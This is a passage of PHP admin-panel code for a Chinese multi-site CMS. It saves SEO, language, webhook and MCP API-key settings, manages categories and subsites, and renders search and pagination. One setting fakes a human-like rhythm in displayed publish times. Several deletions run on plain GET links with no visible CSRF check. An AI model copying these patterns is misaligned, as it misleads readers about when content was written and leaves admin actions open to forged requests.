                if ($nm === '' || mb_strpos($r['name'], $nm) === false) continue;
                $matched++;
                $u = cms_site_url($r);
                if (isset($done[$u])) continue;
                $done[$u] = 1;
                $chk->execute([$u]);
                if ($chk->fetch()) continue;
                $pdo->prepare('INSERT INTO friend_links (site_id,name,url) VALUES (0,?,?)')->execute([$r['name'], $u]);
                $n++;
            }
        }
    }
    header('Location: admin.php?page=friend-batch&added=' . $n . '&matched=' . $matched); exit;
}
// ---- 基本设置 ----
// 基本设置按分组分别保存（v2026.09.19：设置页拆分为 基础信息 / 搜索·AI 优化 / 系统参数 三个子页，
// 只保存当前分组字段，避免保存一个子页时把其它子页的配置清空）
if (isset($_POST['save_settings'])) {
    $grp = (string)($_POST['settings_group'] ?? 'basic');
    // v2026.11.23 首页板块配置：服务卡片 / 数据条 / 关于我们
    if ($grp === 'home') {
        cms_setting_save('home_services', trim((string)($_POST['home_services'] ?? '')));
        cms_setting_save('home_stats', trim((string)($_POST['home_stats'] ?? '')));
        cms_setting_save('home_about', trim((string)($_POST['home_about'] ?? '')));
        cms_setting_save('home_friend_links', trim((string)($_POST['home_friend_links'] ?? '')));
        header('Location: admin.php?page=settings-home&saved=1'); exit;
    }
    if ($grp === 'seo') {
        // 企业实体信息（AI/GEO 统一实体资料，供标题/JSON-LD/llms.txt 调用）
        foreach (['entity_full_name','entity_brand','entity_business','entity_area','entity_intro','entity_address','entity_email'] as $k) {
            cms_setting_save($k, trim((string)($_POST[$k] ?? '')));
        }
        // 主动 API 推送（发布即提交 URL）
        cms_setting_save('push_baidu_site', trim((string)($_POST['push_baidu_site'] ?? '')));
        cms_setting_save('push_baidu_token', trim((string)($_POST['push_baidu_token'] ?? '')));
        cms_setting_save('push_toutiao_api', trim((string)($_POST['push_toutiao_api'] ?? '')));
        cms_setting_save('push_toutiao_token', trim((string)($_POST['push_toutiao_token'] ?? '')));
        cms_setting_save('push_custom_api', trim((string)($_POST['push_custom_api'] ?? '')));
        cms_setting_save('push_custom_token', trim((string)($_POST['push_custom_token'] ?? '')));
        cms_setting_save('seo_show_updatetime', isset($_POST['seo_show_updatetime']) ? '1' : '0');
        // 搜索平台自动推送 / 统计 / 验证代码（原样输出到前台 </head> 前）
        cms_setting_save('push_baidu', (string)($_POST['push_baidu'] ?? ''));
        cms_setting_save('push_toutiao', (string)($_POST['push_toutiao'] ?? ''));
        cms_setting_save('push_other', (string)($_POST['push_other'] ?? ''));

        // v2026.10.20：官网首页 / 教程页 TDK（首页由落地页模板服务端替换；教程页由前台脚本动态应用）
        foreach (['home_title','home_desc','home_kw','jc_title','jc_desc','jc_kw'] as $__tdkK) {
            cms_setting_save($__tdkK, trim((string)($_POST[$__tdkK] ?? '')));
        }
        header('Location: admin.php?page=settings-seo&saved=1'); exit;
    }
    if ($grp === 'tdk') {
        cms_setting_save('seo_title_suffix_on', isset($_POST['seo_title_suffix_on']) ? '1' : '0');
        cms_setting_save('seo_desc_on', isset($_POST['seo_desc_on']) ? '1' : '0');
        // v2026.10.20：保存一次 TDK 即清除旧版遗留后缀模板（前台已不再回退它，纯清理历史数据）
        cms_setting_save('seo_title_suffix_tpl', '');
        foreach (['seo_title_tpl','seo_title_tpl_cat','seo_title_tpl_art','seo_desc_tpl','seo_entity_type','seo_title_maxlen'] as $__k) {
            cms_setting_save($__k, trim((string)($_POST[$__k] ?? '')));
        }
        header('Location: admin.php?page=settings-tdk&saved=1'); exit;
    }
    if ($grp === 'sys') {
        // v2026.10.14：系统参数拆分为独立子页后，各表单只保存自己的字段（防止保存 A 子页时把 B 子页清空）
        if (isset($_POST['prod_form'])) {
            cms_setting_save('product_param_names', trim($_POST['product_param_names'] ?? ''));
            cms_setting_save('product_units', trim($_POST['product_units'] ?? ''));
        }
        if (isset($_POST['db_form'])) {
            cms_setting_save('db_quota_mb', trim($_POST['db_quota_mb'] ?? ''));
            // v2026.11.11：访问日志保留天数 / 访客抽样率 / 容量兜底阈值
            cms_setting_save('crawler_keep_days', (string)max(1, min(90, intval($_POST['crawler_keep_days'] ?? 7))));
            cms_setting_save('crawler_sample_rate', (string)max(1, min(100, intval($_POST['crawler_sample_rate'] ?? 10))));
            cms_setting_save('crawler_max_mb', (string)max(5, min(500, intval($_POST['crawler_max_mb'] ?? 25))));
        }
        // v2026.09.19：分站链接模式（路径模式 / 泛域名模式）—— 二选一单选，兼容旧的复选框字段
        // 注意：只有当「分站链接模式」这张表单提交时才处理，避免保存其它 sys 表单（产品参数/数据库配额）时被误重置
        if (isset($_POST['wildcard_form'])) {
            if (isset($_POST['wildcard_mode'])) {
                cms_setting_save('wildcard_on', (string)$_POST['wildcard_mode'] === 'wild' ? '1' : '0');
            } else {
                cms_setting_save('wildcard_on', isset($_POST['wildcard_on']) ? '1' : '0');
            }
            $wr = strtolower(trim((string)($_POST['wildcard_root'] ?? '')));
            $wr = preg_replace('#^https?://#i', '', $wr);
            $wr = trim(preg_replace('#/.*$#', '', $wr));
            cms_setting_save('wildcard_root', $wr);
        }
        // v2026.09.22：列表显示数量（主站首页 / 分站首页+站点页 / 栏目页）——只在「列表显示数量」表单提交时处理
        if (isset($_POST['limits_form'])) {
            foreach ([['limit_home', 20], ['limit_site', 30], ['limit_cat', 60]] as $__lp) {
                $__lv = intval($_POST[$__lp[0]] ?? 0);
                if ($__lv < 1) $__lv = $__lp[1];
                if ($__lv > 500) $__lv = 500;
                cms_setting_save($__lp[0], (string)$__lv);
            }
        }
        // v2026.09.22：列表显示样式（前台文章列表的排版形态）
        if (isset($_POST['style_form'])) {
            $ls = trim((string)($_POST['list_style'] ?? 'classic'));
            if (!in_array($ls, ['classic', 'text', 'img_left', 'img_right', 'img_top', 'date_left', 'title_date'], true)) $ls = 'classic';
            cms_setting_save('list_style', $ls);
            $lc = intval($_POST['list_cols'] ?? 1);
            if (!in_array($lc, [1, 2, 3], true)) $lc = 1;
            cms_setting_save('list_cols', (string)$lc);
        }
        // v2026.09.22：发布时间节律（批量发布时把显示用的发布时间程序化错开，像人工节律）
        if (isset($_POST['pubtime_form'])) {
            $gmin = intval($_POST['pub_gap_min'] ?? 3);
            $gmax = intval($_POST['pub_gap_max'] ?? 20);
            if ($gmin < 0) $gmin = 0;
            if ($gmax < $gmin) $gmax = $gmin;
            if ($gmax > 720) $gmax = 720;
            cms_setting_save('pub_gap_min', (string)$gmin);
            cms_setting_save('pub_gap_max', (string)$gmax);
        }
        // v2026.09.29：多语言设置（启用语言 / 默认语言）——只在「多语言设置」表单提交时处理
        if (isset($_POST['lang_form'])) {
            $le = trim((string)($_POST['lang_enabled'] ?? 'zh'));
            if (!in_array($le, ['zh', 'en', 'both'], true)) $le = 'zh';
            cms_setting_save('site_lang_enabled', $le);
            $ld = trim((string)($_POST['lang_default'] ?? 'zh'));
            if (!in_array($ld, ['zh', 'en'], true)) $ld = 'zh';
            cms_setting_save('site_lang_default', $ld);
            // v2026.09.29：百度翻译凭据（客户在后台填自己的百度账号；留空=不做机翻回退中文）
            cms_setting_save('fanyi_appid', trim((string)($_POST['fanyi_appid'] ?? '')));
            cms_setting_save('fanyi_key', trim((string)($_POST['fanyi_key'] ?? '')));
            // v2026.09.30：首访按浏览器语言自动跳转到 /en/（默认关闭，需人工确认后开启）
            cms_setting_save('lang_auto_redirect', isset($_POST['lang_auto_redirect']) ? '1' : '0');
        }
        // v2026.10.14：按提交表单的来源子页回跳（白名单校验）
        $__bk = trim((string)($_POST['settings_page'] ?? ''));
        if (!in_array($__bk, ['settings-lang', 'settings-mode', 'settings-prod', 'settings-db', 'settings-sys'], true)) {
            $__bk = (isset($_POST['limits_form']) || isset($_POST['style_form'])) ? 'article-listset' : 'settings-sys';
        }
        header('Location: admin.php?page=' . $__bk . '&saved=1'); exit;
    }
    // basic：企业信息 / 横幅 / 图标 / 声明
    cms_setting_save('icp_beian', trim($_POST['icp_beian'] ?? ''));   // v2026.10.19：网站备案号（官网/教程页脚展示）
    cms_setting_save('company_name', trim($_POST['company_name'] ?? ''));
    cms_setting_save('contact_name', trim($_POST['contact_name'] ?? ''));
    cms_setting_save('contact_phone', trim($_POST['contact_phone'] ?? ''));
    cms_setting_save('banner_title', trim($_POST['banner_title'] ?? ''));
    cms_setting_save('banner_sub', trim($_POST['banner_sub'] ?? ''));
    cms_setting_save('banner_images', trim($_POST['banner_images'] ?? ''));
    cms_setting_save('favicon', trim($_POST['favicon'] ?? ''));
    cms_setting_save('disclaimer', trim($_POST['disclaimer'] ?? ''));
    // 内容声明展示位置：全不选时写 'none'
    $dp = [];
    if (isset($_POST['dp_pages']) && is_array($_POST['dp_pages'])) {
        foreach ($_POST['dp_pages'] as $x) {
            if (in_array($x, ['home', 'site', 'category', 'article'], true)) $dp[] = $x;
        }
    }
    cms_setting_save('disclaimer_pages', $dp ? implode(',', array_unique($dp)) : 'none');
    // v2026.10.14：站点地址（主域名）后台自助修改 —— 归一化为 scheme://host 后写入 settings.base_url
    $bu = trim((string)($_POST['base_url'] ?? ''));
    if ($bu !== '' && !preg_match('#^https?://#i', $bu)) $bu = 'https://' . $bu;
    $__bhost = $bu !== '' ? strtolower((string)(@parse_url($bu, PHP_URL_HOST) ?: '')) : '';
    if ($__bhost !== '' && preg_match('/^[a-z0-9.\-]+$/i', $__bhost)) {
        $__bsch = strtolower((string)(@parse_url($bu, PHP_URL_SCHEME) ?: 'https'));
        $__bport = @parse_url($bu, PHP_URL_PORT);
        cms_setting_save('base_url', $__bsch . '://' . $__bhost . ($__bport ? ':' . $__bport : ''));
    } else {
        cms_setting_save('base_url', '');   // 清空/非法 = 回退 config.php 里的地址
    }
    header('Location: admin.php?page=settings&saved=1'); exit;
}
// ===== v2026.11.01：AI 接口开放（MCP）——把 AI Agent 写好的文章直接推进本站文章列表的指定栏目 =====
// 端点：{站点地址}/mcp.php（MCP Streamable HTTP / JSON-RPC 2.0），鉴权用 API Key。
// 相比「兜客AI授权后台中转」：文章直接进本站栏目，无需中转服务器参与。
if (isset($_POST['mcp_save'])) {
    cms_setting_save('mcp_default_category', trim((string)($_POST['mcp_default_category'] ?? '')));
    cms_setting_save('mcp_site_id', intval($_POST['mcp_site_id'] ?? 0));
    $ds = (string)($_POST['mcp_default_status'] ?? 'draft');
    cms_setting_save('mcp_default_status', in_array($ds, ['draft', 'publish'], true) ? $ds : 'draft');
    header('Location: admin.php?page=settings-mcp&saved=1'); exit;
}
$tcKeyBack = (isset($_POST['key_page']) && $_POST['key_page'] === 'settings-tuchuang') ? 'settings-tuchuang' : 'settings-mcp';
// 2026-12-12：API Key 自定义备注，方便区分用途
if (isset($_POST['api_key_remark_save'])) {
    $kid = intval($_POST['remark_key_id'] ?? 0);
    $rm = mb_substr(trim((string)($_POST['remark_text'] ?? '')), 0, 100);
    if ($kid > 0) {
        try { $pdo->exec("ALTER TABLE api_keys ADD COLUMN remark VARCHAR(100) NOT NULL DEFAULT ''"); } catch (Exception $e) {}
        try { $pdo->prepare('UPDATE api_keys SET remark=? WHERE id=?')->execute([$rm, $kid]); } catch (Exception $e) {}
    }
    header('Location: admin.php?page=' . $tcKeyBack . '&remark_saved=1'); exit;
}
if (isset($_POST['mcp_key_new'])) {
    // 生成新的 API Key（专门给 MCP 用，可随时停用，不影响插件现有对接）
    $newKey = 'dk_mcp_' . bin2hex(random_bytes(12));
    try {
        $pdo->prepare('INSERT INTO api_keys (key_value, scope_sites, quota, status) VALUES (?,?,0,1)')->execute([$newKey, '*']);
        header('Location: admin.php?page=' . $tcKeyBack . '&key_new=1'); exit;
    } catch (Exception $e) {
        header('Location: admin.php?page=' . $tcKeyBack . '&key_err=1'); exit;
    }
}
if (isset($_POST['mcp_key_del'])) {
    $kid = intval($_POST['mcp_key_id'] ?? 0);
    if ($kid > 0) {
        try { $pdo->prepare('DELETE FROM api_keys WHERE id=?')->execute([$kid]); } catch (Exception $e) {}
    }
    header('Location: admin.php?page=' . $tcKeyBack . '&key_del=1'); exit;
}
// ===== v2026.10.15：Webhook 机器人通知（新询盘 / 新投诉推送到企业微信 / 飞书 / 钉钉 / 自定义机器人）=====
$whLibOk = is_file(__DIR__ . '/webhook_lib.php');
if ($whLibOk) require_once __DIR__ . '/webhook_lib.php';
$whFlash = ''; $whFlashOk = false;
if (isset($_POST['wh_save']) && function_exists('dk_wh_save')) {
    dk_wh_save([
        'id' => intval($_POST['wh_id'] ?? 0),
        'name' => trim((string)($_POST['wh_name'] ?? '')),
        'type' => trim((string)($_POST['wh_type'] ?? 'wecom')),
        'url' => trim((string)($_POST['wh_url'] ?? '')),
        'secret' => trim((string)($_POST['wh_secret'] ?? '')),
        'enabled' => isset($_POST['wh_enabled']) ? 1 : 0,
        'events' => [
            'lead_new'       => isset($_POST['ev_lead_new']) ? 1 : 0,
            'complaint_new'  => isset($_POST['ev_complaint_new']) ? 1 : 0,
            'material_quota' => isset($_POST['ev_material_quota']) ? 1 : 0,
            'disk_quota'     => isset($_POST['ev_disk_quota']) ? 1 : 0,
            'db_quota'       => isset($_POST['ev_db_quota']) ? 1 : 0,
        ],
    ]);
    header('Location: admin.php?page=settings-wh&saved=1'); exit;
}
if (isset($_GET['wh_del']) && function_exists('dk_wh_del')) {
    dk_wh_del(intval($_GET['wh_del']));
    header('Location: admin.php?page=settings-wh&delsaved=1'); exit;
}
if (isset($_GET['wh_test']) && function_exists('dk_wh_test')) {
    $whT = dk_wh_get(intval($_GET['wh_test']));
    if ($whT) {
        $whR = dk_wh_test($whT);
        $whFlashOk = !empty($whR['ok']);
        $whFlash = $whFlashOk ? '测试消息已发送成功，请到群里查看。'
            : ('发送失败：' . ($whR['err'] ?? ('HTTP ' . intval($whR['code'] ?? 0) . ' ' . (string)($whR['resp'] ?? ''))));
    } else {
        $whFlash = '未找到该 Webhook 配置。';
    }
}
// v2026.11.01：素材库容量告警阈值 / 冷却（与 Webhook 机器人联动）
if (isset($_POST['mat_quota_save'])) {
    $th = max(1, min(100, intval($_POST['mat_quota_threshold'] ?? 90)));
    $iv = max(1, intval($_POST['mat_quota_interval'] ?? 6));
    cms_setting_save('mat_quota_threshold', (string)$th);
    cms_setting_save('mat_quota_interval', (string)$iv);
    header('Location: admin.php?page=settings-wh&qsaved=1'); exit;
}
// v2026.11.11：磁盘 / 数据库容量告警阈值与冷却
if (isset($_POST['quota_alert_save'])) {
    foreach (array('disk', 'db') as $__qk) {
        $__th = max(1, min(100, intval($_POST[$__qk . '_quota_threshold'] ?? 90)));
        $__iv = max(1, intval($_POST[$__qk . '_quota_interval'] ?? 6));
        cms_setting_save($__qk . '_quota_threshold', (string)$__th);
        cms_setting_save($__qk . '_quota_interval', (string)$__iv);
    }
    header('Location: admin.php?page=settings-wh&qsaved=1'); exit;
}
// v2026.11.01：素材上传设置（单图大小上限 / 允许后缀）——对接插件「存储接口配置 → 兜客图床」类型时生效
if (isset($_POST['mat_upload_save'])) {
    $mb = max(1, min(100, intval($_POST['mat_max_size_mb'] ?? 10)));
    $extRaw = trim((string)($_POST['mat_allowed_ext'] ?? ''));
    $clean = [];
    foreach (explode(',', $extRaw) as $e) {
        $e = strtolower(trim($e, " .\t\r\n"));
        if (preg_match('/^[a-z0-9]+$/', $e)) $clean[] = $e;
    }
    if (empty($clean)) $clean = ['jpg', 'jpeg', 'png', 'gif', 'webp', 'bmp'];
    cms_setting_save('mat_max_size_mb', (string)$mb);
    cms_setting_save('mat_allowed_ext', implode(',', $clean));
    header('Location: admin.php?page=settings-tuchuang&usaved=1'); exit;
}
// v2026.11.02：默认配图（AI 接口推文自动插图）——插件/MCP 推文入库时从素材库指定分组按段落插图
if (isset($_POST['mcp_img_save'])) {
    $imgG = intval($_POST['mcp_img_group'] ?? 0);
    $imgC = max(1, min(10, intval($_POST['mcp_img_count'] ?? 2)));
    cms_setting_save('mcp_img_group', (string)$imgG);
    cms_setting_save('mcp_img_count', (string)$imgC);
    header('Location: admin.php?page=settings-mcp&isaved=1'); exit;
}
// v2026.09.19：服务地区显示方式（询盘浮窗「站点名（服务 XX）」的地区写法）——归属询盘设置
if (isset($_POST['save_inquiry_area'])) {
    $sam = in_array($_POST['service_area_mode'] ?? '', ['prov_city', 'city_dist', 'local'], true) ? $_POST['service_area_mode'] : 'prov_city';
    cms_setting_save('service_area_mode', $sam);
    cms_setting_save('service_area_suffix', trim((string)($_POST['service_area_suffix'] ?? '')));
    header('Location: admin.php?page=inquiry&saved=1'); exit;
}
// ---- 询盘设置（傻瓜式：预置字段 + 开启/关闭 + 排序）----
if (isset($_POST['save_inquiry'])) {
    // 保存全部预置字段（含未启用的 enabled=0），保证「取消勾选」与排序能持久化
    $out = [];
    foreach (cms_inquiry_presets() as $i => $p) {
        $k = $p['k'];
        $lb = trim($_POST['lb_' . $k] ?? '');
        $out[] = [
            'k' => $k,
            'label' => ($lb !== '' ? $lb : $p['label']),
            'type' => $p['type'],
            'required' => !empty($_POST['rq_' . $k]) ? 1 : 0,
            'enabled' => !empty($_POST['en_' . $k]) ? 1 : 0,
            'order' => intval($_POST['od_' . $k] ?? ($i + 1)),
        ];
    }
    usort($out, function ($a, $b) { return $a['order'] - $b['order']; });
    cms_setting_save('inquiry_config', json_encode($out, JSON_UNESCAPED_UNICODE));
    header('Location: admin.php?page=inquiry&saved=1'); exit;
}
if (isset($_POST['save_cat'])) {
    $cid = intval($_POST['id'] ?? 0);
    $sort = intval($_POST['sort_order'] ?? 0);
    $nameEn = trim($_POST['name_en'] ?? '');
    if ($cid) {
        // v5.28.17：补存栏目英文名称 name_en
        $pdo->prepare('UPDATE categories SET site_id=?,parent_id=?,type=?,name=?,name_en=?,slug=?,sort_order=? WHERE id=?')
            ->execute([intval($_POST['site_id'] ?? 1), intval($_POST['parent_id'] ?? 0), $_POST['type'] ?? 'news', $_POST['name'] ?? '', $nameEn, $_POST['slug'] ?? '', $sort, $cid]);
    } else {
        $pdo->prepare('INSERT INTO categories (site_id,parent_id,type,name,name_en,slug,sort_order) VALUES (?,?,?,?,?,?,?)')
            ->execute([intval($_POST['site_id'] ?? 1), intval($_POST['parent_id'] ?? 0), $_POST['type'] ?? 'news', $_POST['name'] ?? '', $nameEn, $_POST['slug'] ?? '', $sort]);
    }
    header('Location: admin.php?page=categories&ok=1'); exit;
}
// 批量保存导航排序（导航栏目列表页行内输入，数字越小越靠前）
if (isset($_POST['save_cat_sorts'])) {
    $sorts = $_POST['sorts'] ?? [];
    if (is_array($sorts)) {
        $st = $pdo->prepare('UPDATE categories SET sort_order=? WHERE id=?');
        foreach ($sorts as $cid => $v) $st->execute([intval($v), intval($cid)]);
    }
    header('Location: admin.php?page=categories&ok=1'); exit;
}
if (isset($_GET['del_cat'])) {
    $pdo->prepare('DELETE FROM categories WHERE id=?')->execute([intval($_GET['del_cat'])]);
    header('Location: admin.php?page=categories'); exit;
}
// 批量删除分站（主站受保护）
if (isset($_POST['batch_del_sites'])) {
    $ids = array_filter(array_map('intval', (array)($_POST['ids'] ?? [])));
    $n = 0;
    foreach ($ids as $id) {
        $st = $pdo->prepare('SELECT level FROM sites WHERE id=?'); $st->execute([$id]);
        $row = $st->fetch();
        if (!$row || $row['level'] === 'main') continue;
        $pdo->prepare('DELETE FROM sites WHERE id=?')->execute([$id]);
        $n++;
    }
    header('Location: admin.php?page=sites&del_ok=' . $n); exit;
}
// 一键把所有分站路径名转成拼音（前端算好 slug_map 提交）
if (isset($_POST['regen_slugs'])) {
    $map = json_decode($_POST['slug_map'] ?? '', true);
    if (!is_array($map)) $map = [];
    $chk = $pdo->prepare('SELECT id FROM sites WHERE slug=? AND id<>? LIMIT 1');
    $upd = $pdo->prepare('UPDATE sites SET slug=? WHERE id=?');
    $n = 0;
    foreach ($map as $id => $slug) {
        $id = intval($id); $slug = slugify_cn($slug);
        if (!$id || $slug === '') continue;
        $st = $pdo->prepare('SELECT level FROM sites WHERE id=?'); $st->execute([$id]);
        $row = $st->fetch();
        if (!$row || $row['level'] === 'main') continue;
        $base = $slug; $i = 2;
        while (true) { $chk->execute([$slug, $id]); if (!$chk->fetch()) break; $slug = $base . '-' . $i++; }
        $upd->execute([$slug, $id]); $n++;
    }
    header('Location: admin.php?page=sites&slug_ok=' . $n); exit;
}
if (isset($_POST['save_link'])) {
    $kw = trim($_POST['keyword'] ?? ''); $url = trim($_POST['url'] ?? '');
    $sid = intval($_POST['site_id'] ?? 0);
    $lid = intval($_POST['id'] ?? 0);
    if ($kw !== '' && $url !== '') {
        if ($lid) {
            $pdo->prepare('UPDATE internal_links SET site_id=?,keyword=?,url=? WHERE id=?')->execute([$sid, $kw, $url, $lid]);
        } else {
            $pdo->prepare('INSERT INTO internal_links (site_id,keyword,url) VALUES (?,?,?) ON DUPLICATE KEY UPDATE url=?')->execute([$sid, $kw, $url, $url]);
        }
    }
    header('Location: admin.php?page=links'); exit;
}
if (isset($_GET['del_link'])) {
    $pdo->prepare('DELETE FROM internal_links WHERE id=?')->execute([intval($_GET['del_link'])]);
    header('Location: admin.php?page=links'); exit;
}
if (isset($_GET['handle_complaint'])) {
    $pdo->prepare('UPDATE complaints SET status=1 WHERE id=?')->execute([intval($_GET['handle_complaint'])]);
    header('Location: admin.php?page=complaints'); exit;
}
// 删除询盘 / 投诉
if (isset($_GET['del_lead'])) {
    $pdo->prepare('DELETE FROM leads WHERE id=?')->execute([intval($_GET['del_lead'])]);
    header('Location: admin.php?page=leads'); exit;
}
if (isset($_GET['del_complaint'])) {
    $pdo->prepare('DELETE FROM complaints WHERE id=?')->execute([intval($_GET['del_complaint'])]);
    header('Location: admin.php?page=complaints'); exit;
}

// 修改管理员密码（需校验当前密码）
$pwdMsg = '';
if (isset($_POST['change_pwd'])) {
    $cur = (string)($_POST['cur_pass'] ?? '');
    $new = (string)($_POST['new_pass'] ?? '');
    $rep = (string)($_POST['rep_pass'] ?? '');
    $u = $_SESSION['admin_user'] ?? '';
    if ($u === '') { $pwdMsg = '会话已失效，请重新登录'; }
    elseif (strlen($new) < 6) { $pwdMsg = '新密码至少 6 位'; }
    elseif ($new !== $rep) { $pwdMsg = '两次输入的新密码不一致'; }
    elseif (!admin_login_ok($u, $cur)) { $pwdMsg = '当前密码不正确'; }
    else {
        admin_change_password($u, $new);
        $pwdMsg = 'ok';
    }
}

// v2026.09.18：修改管理员登录账号（必须是手机号，需校验当前密码）
// 目的：老客户可把 CMS 账号改成与「兜客AI 插件」登录账号一致，只记一套账密
$userMsg = '';
if (isset($_POST['change_user'])) {
    $u = (string)($_SESSION['admin_user'] ?? '');
    $nu = trim((string)($_POST['new_user'] ?? ''));
    $cur = (string)($_POST['user_cur_pass'] ?? '');
    if ($u === '' || $u === '密钥登录') {
        $userMsg = '当前为「密钥快捷登录」，请退出后用账号 + 密码登录再来修改账号';
    } else {
        $r = admin_change_username($u, $nu, $cur);
        if ($r === true) { $_SESSION['admin_user'] = $nu; $userMsg = 'ok'; }
        else $userMsg = is_string($r) ? $r : '修改失败，请稍后重试';
    }
}

// ---------------- 数据 ----------------
$page = $_GET['page'] ?? 'dashboard';

// ---------------- v1.9 自助升级（内嵌页，提交后在此处理，避免跳出后台）----------------
$dkUpMsg = ''; $dkUpMsgType = '';
if ($page === 'update' && ($_SERVER['REQUEST_METHOD'] ?? '') === 'POST') {
    $dkUpStep = (string)($_POST['up_step'] ?? '');
    try {
        if ($dkUpStep === 'do') {
            $__m = cms_upgrade_fetch_manifest();
            $__old = cms_current_version();
            $__r = cms_upgrade_apply($__m['package']);
            $dkUpMsg = '升级完成：v' . $__old . ' → v' . $__m['package']['version'] . '，已覆盖 ' . $__r['count'] . ' 个程序文件。备份编号 ' . $__r['ts'] . '。如样式未变请按 Ctrl+F5 强制刷新缓存。';
            $dkUpMsgType = 'ok';
        } elseif ($dkUpStep === 'rollback') {
            $__n = cms_upgrade_rollback((string)($_POST['ts'] ?? ''));
            $dkUpMsg = '已回滚，恢复 ' . $__n . ' 个文件。请刷新确认站点正常。';
            $dkUpMsgType = 'ok';
        }
    } catch (Exception $dkUpE) {
        $dkUpMsg = $dkUpE->getMessage();
        $dkUpMsgType = 'err';
    }
}
// 列表页通用搜索（站点/栏目/文章/产品/问答/单页/素材/内链/友链/询盘/投诉等列表页均支持 ?q= 关键词过滤）
$q = trim((string)($_GET['q'] ?? ''));
$ql = '%' . $q . '%';
// 通用列表搜索框（$hidden: 需要随搜索一起提交的 GET 参数，如 page/g）
// 注意：全局 CSS input[type=text]{width:100%} 会让搜索框在 flex 里撑满整行、把按钮挤到下一行，
// 这里显式 flex 布局 + 弹性宽度，搜索框会利用标题与按钮之间的空闲空间（不超过 480px）。
function dk_list_search($q, $hidden = []) {
    $h = '<form method="get" style="display:flex;gap:8px;align-items:center;flex-wrap:wrap;margin:0;flex:1 1 240px;min-width:200px;max-width:480px">';
    foreach ($hidden as $k => $v) $h .= '<input type="hidden" name="' . h($k) . '" value="' . h($v) . '">';
    $h .= '<input type="text" name="q" value="' . h($q) . '" placeholder="输入关键词搜索…" style="flex:1 1 auto;width:auto;min-width:140px"> '
        . '<button class="btn btn-primary" style="flex-shrink:0">搜索</button>';
    if ($q !== '') $h .= '<a class="btn btn-line" style="flex-shrink:0" href="admin.php?page=' . h($hidden['page'] ?? '') . '">重置</a>';
    return $h . '</form>';
}
// v2026.09.28：通用分页组件（每页条数下拉 + 页码窗口 + 跳页），与站点列表同款交互，全后台列表统一使用
// $page/$pages/$total/$off：当前页/总页数/总条数/本页起始偏移
// $pageKey：页码 GET 参数名（mp/ap/pp…）；$baseQuery：除页码外固定 query（如 'page=materials&g=0'）
// $opts：per(当前每页) perKey(每页参数名) perOpts(可选项) q(搜索词) unit(单位) keep(额外随页携带的参数)
function dk_pager($page, $pages, $total, $off, $per, $pageKey, $baseQuery, $opts = []) {
    $perKey = (string)($opts['perKey'] ?? 'per');
    $perOpts = $opts['perOpts'] ?? [20, 50, 100, 200];
    $q = (string)($opts['q'] ?? '');
    $unit = (string)($opts['unit'] ?? '条');
    $keep = $opts['keep'] ?? [];
    $jsBase = 'admin.php?' . $baseQuery;
    $jsQ = $q !== '' ? '&q=' . urlencode($q) : '';
    $jsKeep = '';
    foreach ($keep as $k => $v) $jsKeep .= '&' . h($k) . '=' . urlencode($v);
    $mk = function ($p) use ($jsBase, $jsQ, $jsKeep, $pageKey, $perKey, $per) {
        return h($jsBase . '&' . $pageKey . '=' . $p . '&' . $perKey . '=' . $per . $jsQ . $jsKeep);
    };
    $h = '<div class="pager">';
    $h .= '<span class="pager-info">第 ' . ($off + 1) . '-' . min($off + $per, max($total, 1)) . ' ' . $unit . ' / 共 ' . $total . ' ' . $unit . '</span>';
    $h .= '<span class="pager-ctl">每页 <select onchange="location.href=\'' . h($jsBase) . '&' . $perKey . '=\'+this.value+\'&' . $pageKey . '=1' . h($jsQ . $jsKeep) . '\'">';
    foreach ($perOpts as $opt) $h .= '<option value="' . $opt . '"' . ($per === $opt ? ' selected' : '') . '>' . $opt . '</option>';
    $h .= '</select> 条</span>';
    $h .= '<span class="pager-nav">';
    $h .= $page > 1 ? '<a href="' . $mk($page - 1) . '">‹ 上一页</a>' : '<span class="dis">‹ 上一页</span>';
    $winStart = max(1, $page - 2); $winEnd = min($pages, $page + 2);
    if ($winStart > 1) $h .= '<a href="' . $mk(1) . '">1</a>' . ($winStart > 2 ? '<span class="dots">…</span>' : '');
    for ($pi = $winStart; $pi <= $winEnd; $pi++) $h .= $pi === $page ? '<span class="cur">' . $pi . '</span>' : '<a href="' . $mk($pi) . '">' . $pi . '</a>';
    if ($winEnd < $pages) $h .= ($winEnd < $pages - 1 ? '<span class="dots">…</span>' : '') . '<a href="' . $mk($pages) . '">' . $pages . '</a>';
    $h .= $page < $pages ? '<a href="' . $mk($page + 1) . '">下一页 ›</a>' : '<span class="dis">下一页 ›</span>';
    $h .= '</span>';
    if ($pages > 1) {
        $jumpPre = h($jsBase . '&' . $pageKey . '=');
        $jumpSuf = h('&' . $perKey . '=' . $per . $jsQ . $jsKeep);
        $h .= '<span class="pager-jump">跳至 <input type="number" min="1" max="' . $pages . '" value="' . $page . '" onchange="dkJumpTo(this,' . $pages . ',\'' . $jumpPre . '\',\'' . $jumpSuf . '\')"> 页</span>';
    }
    return $h . '</div>';
}
$sites = $pdo->query('SELECT id,parent_id,level,name,slug,domain,status,template,vars FROM sites ORDER BY id')->fetchAll();
// v2026.09.19 性能：后台各列表数据改为「按当前页面惰性加载」，
// 打开任意页面不再全量拉取 栏目/文章/产品/问答/单页/素材（3397 分站时首屏明显变快）
$dkNeed = function ($list) use ($page) { return in_array($page, (array)$list, true); };
$cats = [];
if ($dkNeed(['categories', 'article-edit', 'product-edit', 'faq-edit', 'page-edit', 'cat-add'])) {
    if ($q !== '') {
        $st = $pdo->prepare('SELECT c.id,c.site_id,c.type,c.name,c.slug,c.sort_order,s.name AS site_name FROM categories c LEFT JOIN sites s ON s.id=c.site_id WHERE c.name LIKE ? OR c.slug LIKE ? OR s.name LIKE ? ORDER BY c.sort_order, c.id');
        $st->execute([$ql, $ql, $ql]); $cats = $st->fetchAll();
    } else {
        $cats = $pdo->query('SELECT c.id,c.site_id,c.type,c.name,c.slug,c.sort_order,s.name AS site_name FROM categories c LEFT JOIN sites s ON s.id=c.site_id ORDER BY c.sort_order, c.id')->fetchAll();
    }
}
// 各栏目内容数量（导航栏目列表展示，方便判断栏目是否已投产）
$catCounts = [];
if ($dkNeed(['categories'])) {
    foreach ($pdo->query('SELECT category_id, COUNT(*) AS n FROM articles GROUP BY category_id')->fetchAll() as $r) $catCounts[intval($r['category_id'])] = intval($r['n']);
}
// 文章/产品/问答/单页：各自独立的管理列表（支持关键词搜索标题/站点名）
$artsCond = ''; $artsArgs = [];
if ($q !== '') { $artsCond = ' AND (a.title LIKE ? OR s.name LIKE ?)'; $artsArgs = [$ql, $ql]; }
